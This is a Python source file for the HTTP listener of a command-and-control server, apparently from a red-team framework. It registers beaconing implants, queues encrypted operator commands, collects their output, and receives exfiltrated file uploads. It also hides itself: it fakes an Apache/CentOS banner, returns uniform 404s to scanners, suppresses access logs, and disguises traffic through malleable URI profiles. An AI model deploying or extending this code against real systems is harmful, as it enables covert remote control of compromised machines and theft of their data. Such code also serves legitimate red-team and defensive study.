from http.server import BaseHTTPRequestHandler, HTTPServer
from socketserver import ThreadingMixIn
from urllib.parse import parse_qs, unquote, unquote_plus, urlparse
import os
from os import path
from c2.crypto.encryption import create_cipher
from c2.server import console
from config import ConfigError
from config.profile_handler import build_server_response

# Fallback when server.max_upload_bytes is absent or unusable. 64 MiB is generous
# for an implant upload and small enough that a hostile Content-Length cannot OOM
# a modest team server.
DEFAULT_MAX_UPLOAD_BYTES = 64 * 1024 * 1024

# `_http_response(request_type=...)` sentinel: infer from the request path.
AUTO_REQUEST_TYPE = "__auto__"


class ThreadedHTTPServer(ThreadingMixIn, HTTPServer):
    daemon_threads = True


class C2Handler(BaseHTTPRequestHandler):
    server_version = "Apache/2.4.58"
    sys_version = "(CentOS)"

    config = None
    session_mgr = None
    activity_log = None
    profile = None
    uri_map = None  # Maps request_type -> URI pattern string
    _warned_bad_key: set[str] = set()  # source addresses already told about a key mismatch

    @property
    def cipher(self):
        if not hasattr(self, "_cipher"):
            self._cipher = create_cipher(self.config.encryption.key)
        return self._cipher

    def _init_uri_map(self):
        """Build a map of request_type -> URI base path for matching incoming requests."""
        if self.__class__.uri_map is not None:
            return

        self.__class__.uri_map = {}

        if self.profile:
            http_section = self.profile.get("http", {})
            for req_type in ("request", "file_request", "file_upload", "response", "cwd_response"):
                uri_pattern = http_section.get(req_type, {}).get("uri_pattern", "")
                self.__class__.uri_map[req_type] = uri_pattern
        else:
            self.__class__.uri_map = {
                "request": self.config.http.cmd_request_path,
                "file_request": self.config.http.file_request_path,
                "file_upload": self.config.http.file_upload_path,
                "response": self.config.http.response_path,
                "cwd_response": self.config.http.cwd_response_path,
            }

    def _warn_bad_key_once(self) -> None:
        """Name a key mismatch without repeating the ciphertext every beacon.

        A wrong key fails decryption on every poll. Re-dumping the full token each
        time is noise and logs the envelope; one line per source address naming the
        cause (the same `encryption.key` the client warns about) is enough.
        """
        addr = self.client_address[0]
        if addr in self.__class__._warned_bad_key:
            return
        self.__class__._warned_bad_key.add(addr)
        console.say(
            f"Failed to decrypt client identifier from {addr}; "
            f"check that client and server use the same encryption.key."
        )

    def _extract_data_from_path(self, uri_map_key: str) -> str:
        """Extract the data portion from the request path.
        Works for both static patterns (e.g. /book?isbn=DATA) and profile patterns (e.g. /js/main.js?v=abc&data=DATA)."""
        self._init_uri_map()
        base_uri = self.uri_map.get(uri_map_key, "")

        if self.profile:
            parsed = urlparse(self.path)
            qs = parse_qs(parsed.query)
            if "data" in qs:
                return qs["data"][0]
            # Fall back to stripping the base URI
            if base_uri and self.path.startswith(base_uri):
                remainder = self.path[len(base_uri):]
                if remainder.startswith("?"):
                    remainder = remainder.split("&", 1)[-1] if "&" in remainder else ""
                return unquote(remainder)
            return self.path
        else:
            # Static config: data is everything after the base URI.
            # The client percent-encodes the Fernet token, so decode before decrypting.
            if base_uri and self.path.startswith(base_uri):
                return unquote(self.path[len(base_uri):])
            return unquote(self.path)

    def _match_path(self, uri_map_key: str) -> bool:
        """Check if the current request path matches a URI map key."""
        self._init_uri_map()
        base_uri = self.uri_map.get(uri_map_key, "")
        if not base_uri:
            return self.path == self.uri_map.get(uri_map_key, "/")
        return self.path.startswith(base_uri)

    def _handle_unsupported_method(self):
        """Answer any HTTP method the protocol does not speak, quietly.

        The stdlib's fallback for a missing `do_<METHOD>` is `send_error(501)`,
        which emits an HTML error page and an access-log line through
        `log_message()`. A scanner that sends HEAD or OPTIONS should get the
        same shaped 404 an unknown GET path gets, not a banner that names
        Python's http.server.
        """
        console.say(
            f"{self.client_address[0]} accessed {self.path} "
            f"via {getattr(self, 'command', '?')}"
        )
        self._http_response(404)

    do_HEAD = _handle_unsupported_method
    do_OPTIONS = _handle_unsupported_method
    do_DELETE = _handle_unsupported_method
    do_PATCH = _handle_unsupported_method
    do_TRACE = _handle_unsupported_method
    do_CONNECT = _handle_unsupported_method

    def do_GET(self):
        self._init_uri_map()

        if self._match_path("request"):
            self._handle_cmd_request()
        elif self._match_path("file_request"):
            self._handle_file_request()
        else:
            console.say(f"{self.client_address[0]} accessed {self.path} via GET")
            self._http_response(404)

    def _handle_cmd_request(self):
        raw_client = self._extract_data_from_path("request")

        try:
            client_str = self.cipher.decrypt(raw_client.encode()).decode()
        except Exception:
            self._warn_bad_key_once()
            self._http_response(400, request_type="request")
            return

        session_id = self.session_mgr.register_client(client_str)
        account, hostname = self.session_mgr.get_client_parts(session_id)

        if session_id == self.session_mgr.active_session_id:
            command = self.session_mgr.dequeue_command(session_id)
            if command is None:
                self._http_response(404, request_type="request")
                return

            self._http_response(
                200,
                body=self.cipher.encrypt(command.encode()),
                request_type="request",
            )

            if self.activity_log:
                self.activity_log.log_command(session_id, command)

            if command.startswith("client kill"):
                # Drop the whole record, not just the name: leaving last_seen and
                # any queued commands behind resurrects a dead id in `sessions`.
                self.session_mgr.kill_session(session_id, reason="client kill")
                console.say(f"{account}@{hostname} has been killed.")
        else:
            self._http_response(404, request_type="request")

    def _handle_file_request(self):
        raw_filepath = self._extract_data_from_path("file_request")

        try:
            filepath = self.cipher.decrypt(raw_filepath.encode()).decode()
        except Exception:
            console.say(f"Failed to decrypt filepath from {self.path}")
            self._http_response(400, request_type="file_request")
            return

        # Cap the download like PUT and POST cap uploads: the implant holds the
        # channel's only credential, so a multi-gigabyte path it names must not
        # be read into memory in one shot (#47 closed that for uploads, #137 for
        # the GET download).
        limit = self._max_upload_bytes()
        try:
            size = os.path.getsize(filepath)
            if limit and size > limit:
                console.say(
                    f"Refusing download of {size} bytes "
                    f"(limit {limit}) from {self.client_address[0]}"
                )
                self._http_response(413, request_type="file_request")
                return
            with open(filepath, "rb") as f:
                payload = self.cipher.encrypt(f.read())
        except (FileNotFoundError, OSError):
            console.say(f"{filepath} not found on server.")
            self._http_response(404, request_type="file_request")
            return
        self._http_response(200, body=payload, request_type="file_request")

    def do_POST(self):
        self._init_uri_map()

        if self._match_path("response"):
            self._record_output("response")
        elif self._match_path("cwd_response"):
            # `cd` answers on its own endpoint: still update the operator prompt,
            # but record it too, or the engagement log silently loses every
            # directory change (#39). A body we could not decrypt must not blank
            # the prompt or write a phantom row (#120). None means the POST
            # failed; "" is a successful decrypt of empty plaintext.
            new_cwd = self._handle_post_data("cwd_response")
            if new_cwd is None:
                return
            self.session_mgr.active_cwd = new_cwd
            self._log_response(new_cwd)
        else:
            console.say(f"{self.client_address[0]} accessed {self.path} via POST")
            self._http_response(404)

    def _record_output(self, request_type: str) -> None:
        """Read a response POST, print it, and pair it with its command row.

        None means there is no usable body (missing Content-Length or a body
        that will not decrypt). Recording that as "" would either steal the
        next command's output or insert a command-less junk row. A successful
        decrypt of empty plaintext is still a result and is printed and logged.
        """
        data = self._handle_post_data(request_type)
        if data is None:
            return
        console.say(data)
        self._log_response(data)

    def _log_response(self, data: str) -> None:
        """Attach output to the command that produced it.

        The wire protocol carries no id, so the log matches the most recent
        output-less command for this session; a spontaneous POST falls back to its
        own row. `cd` is the same shape: the command row was written when the
        command was dequeued, so the `/title` POST pairs with it 1:1.

        The matching rule lives in `SessionManager.record_output()` because the
        WebSocket transport needs exactly the same one; duplicating it here
        would let the two transports drift and start pairing results with the
        wrong commands.
        """
        self.session_mgr.record_output(data)

    def do_PUT(self):
        self._init_uri_map()
        # Resolve against the config file even when a handler is constructed
        # directly; run_server() has already stored the same absolute path.
        storage = self.config.resolve_path(self.config.server.storage_dir)

        if self._match_path("file_upload"):
            content_length = self.headers.get("Content-Length")
            if not content_length:
                console.say("Missing Content-Length in PUT")
                self._http_response(400, request_type="file_upload")
                return

            # Parse before trusting it: a non-numeric header used to raise
            # ValueError inside the request thread.
            try:
                file_length = int(content_length)
            except (TypeError, ValueError):
                console.say(f"Invalid Content-Length in PUT: {content_length!r}")
                self._http_response(400, request_type="file_upload")
                return

            if file_length < 0:
                self._http_response(400, request_type="file_upload")
                return

            # Refuse oversized bodies before reading a single byte. Without this a
            # single request can ask the server to buffer gigabytes and take it down.
            limit = self._max_upload_bytes()
            if limit and file_length > limit:
                console.say(
                    f"Refusing upload of {file_length} bytes "
                    f"(limit {limit}) from {self.client_address[0]}"
                )
                self._http_response(413, request_type="file_upload")
                return

            # For file upload, extract filename from the path
            file_upload_uri = self.uri_map.get("file_upload", "")
            if self.path.startswith(file_upload_uri + "/"):
                encrypted_filename = unquote(self.path[len(file_upload_uri) + 1:])
            else:
                encrypted_filename = self._extract_data_from_path("file_upload")

            try:
                filename = self.cipher.decrypt(encrypted_filename.encode()).decode()
            except Exception:
                console.say(f"Failed to decrypt filename from {self.path}")
                self._http_response(400, request_type="file_upload")
                return

            filename = path.basename(filename) or "upload.bin"
            incoming_file = path.join(storage, filename)

            raw_data = self.rfile.read(file_length)
            try:
                plaintext = self.cipher.decrypt(raw_data)
            except Exception:
                console.say(f"Failed to decrypt file data for {incoming_file}")
                self._http_response(400, request_type="file_upload")
                return

            # Write to a temp name and rename, so a partial or failed upload can
            # never leave a truncated file under the real name.
            tmp_file = incoming_file + ".part"
            try:
                with open(tmp_file, "wb") as f:
                    f.write(plaintext)
                os.replace(tmp_file, incoming_file)
            except OSError as exc:
                console.say(f"Unable to write {incoming_file}: {exc}")
                try:
                    os.unlink(tmp_file)
                except OSError:
                    pass
                self._http_response(500, request_type="file_upload")
                return

            self._http_response(200, request_type="file_upload")
            console.say(f"{incoming_file} has been written to server.")
        else:
            console.say(f"{self.client_address[0]} accessed {self.path} via PUT")
            self._http_response(404)

    def _max_upload_bytes(self) -> int:
        """Configured upload cap in bytes, or 0 for unlimited."""
        try:
            value = self.config.server.max_upload_bytes
        except (AttributeError, ConfigError):
            value = DEFAULT_MAX_UPLOAD_BYTES
        if value is None:
            return 0
        try:
            return max(0, int(value))
        except (TypeError, ValueError):
            console.say(f"Invalid max_upload_bytes {value!r}; using {DEFAULT_MAX_UPLOAD_BYTES}")
            return DEFAULT_MAX_UPLOAD_BYTES

    def _handle_post_data(self, request_type: str = "response") -> str | None:
        """Return the decrypted POST body, or None when there is no usable body."""
        content_length = self.headers.get("Content-Length")
        if not content_length:
            console.say("Missing Content-Length in POST")
            self._http_response(400)
            return None

        # Parse before trusting it: a non-numeric header used to raise
        # ValueError inside the request thread, after a 200 had already gone out.
        try:
            body_length = int(content_length)
        except (TypeError, ValueError):
            console.say(f"Invalid Content-Length in POST: {content_length!r}")
            self._http_response(400)
            return None

        if body_length < 0:
            self._http_response(400)
            return None

        # A POST body is an upload in every sense that matters: apply the same
        # cap PUT enforces, before reading a single byte. Otherwise a hostile
        # Content-Length can block the handler thread buffering gigabytes.
        limit = self._max_upload_bytes()
        if limit and body_length > limit:
            console.say(
                f"Refusing POST of {body_length} bytes "
                f"(limit {limit}) from {self.client_address[0]}"
            )
            self._http_response(413)
            return None

        raw_data = self.rfile.read(body_length)
        try:
            client_data = raw_data.decode()
        except UnicodeDecodeError:
            console.say("Invalid UTF-8 in POST body")
            self._http_response(400)
            return None

        # Use the profile's post_key for this request type if available, else the config default
        response_key = self.config.http.response_key
        if self.profile:
            request_config = self.profile.get("http", {}).get(request_type, {})
            response_key = request_config.get("post_key", response_key)

        client_data = client_data.replace(f"{response_key}=", "", 1)
        client_data = unquote_plus(client_data)

        try:
            plaintext = self.cipher.decrypt(client_data.encode()).decode()
        except Exception:
            console.say("Failed to decrypt POST data")
            self._http_response(400)
            return None

        # Only tell the implant its result was accepted once it really was.
        self._http_response(200)
        return plaintext

    def _infer_response_type(self) -> str | None:
        """Which profile block shapes a reply when the caller did not name one."""
        try:
            self._init_uri_map()
            for key in ("request", "file_request", "file_upload", "response", "cwd_response"):
                if self._match_path(key):
                    return key
        except Exception:
            pass
        return None

    def _http_response(
        self,
        code: int,
        body: bytes | str | None = None,
        request_type: str | None = AUTO_REQUEST_TYPE,
    ):
        """Every reply goes through here: status, profile-shaped headers, body.

        With no profile the response is unchanged (status line only), which keeps
        the default config's bare protocol replies. With a profile active, the
        matching profile block supplies response headers/body (or the handler's
        protocol payload when it has one) and a Content-Length.
        """
        if request_type is AUTO_REQUEST_TYPE:
            request_type = self._infer_response_type()
        status, headers, payload = build_server_response(
            self.profile,
            request_type=request_type,
            code=code,
            body=body,
            config=self.config,
        )
        self.send_response(status)
        if headers or self.profile:
            for key, value in headers.items():
                self.send_header(key, value)
            self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        # A HEAD reply advertises the same headers but carries no body.
        if payload and getattr(self, "command", "") != "HEAD":
            self.wfile.write(payload)

    def log_request(self, code="-", size="-"):
        return

    def log_message(self, format, *args):
        # `send_error()` (the stdlib 501 fallback) logs through this, not
        # `log_request()`. No-op it too so no path leaks an access-log line.
        return
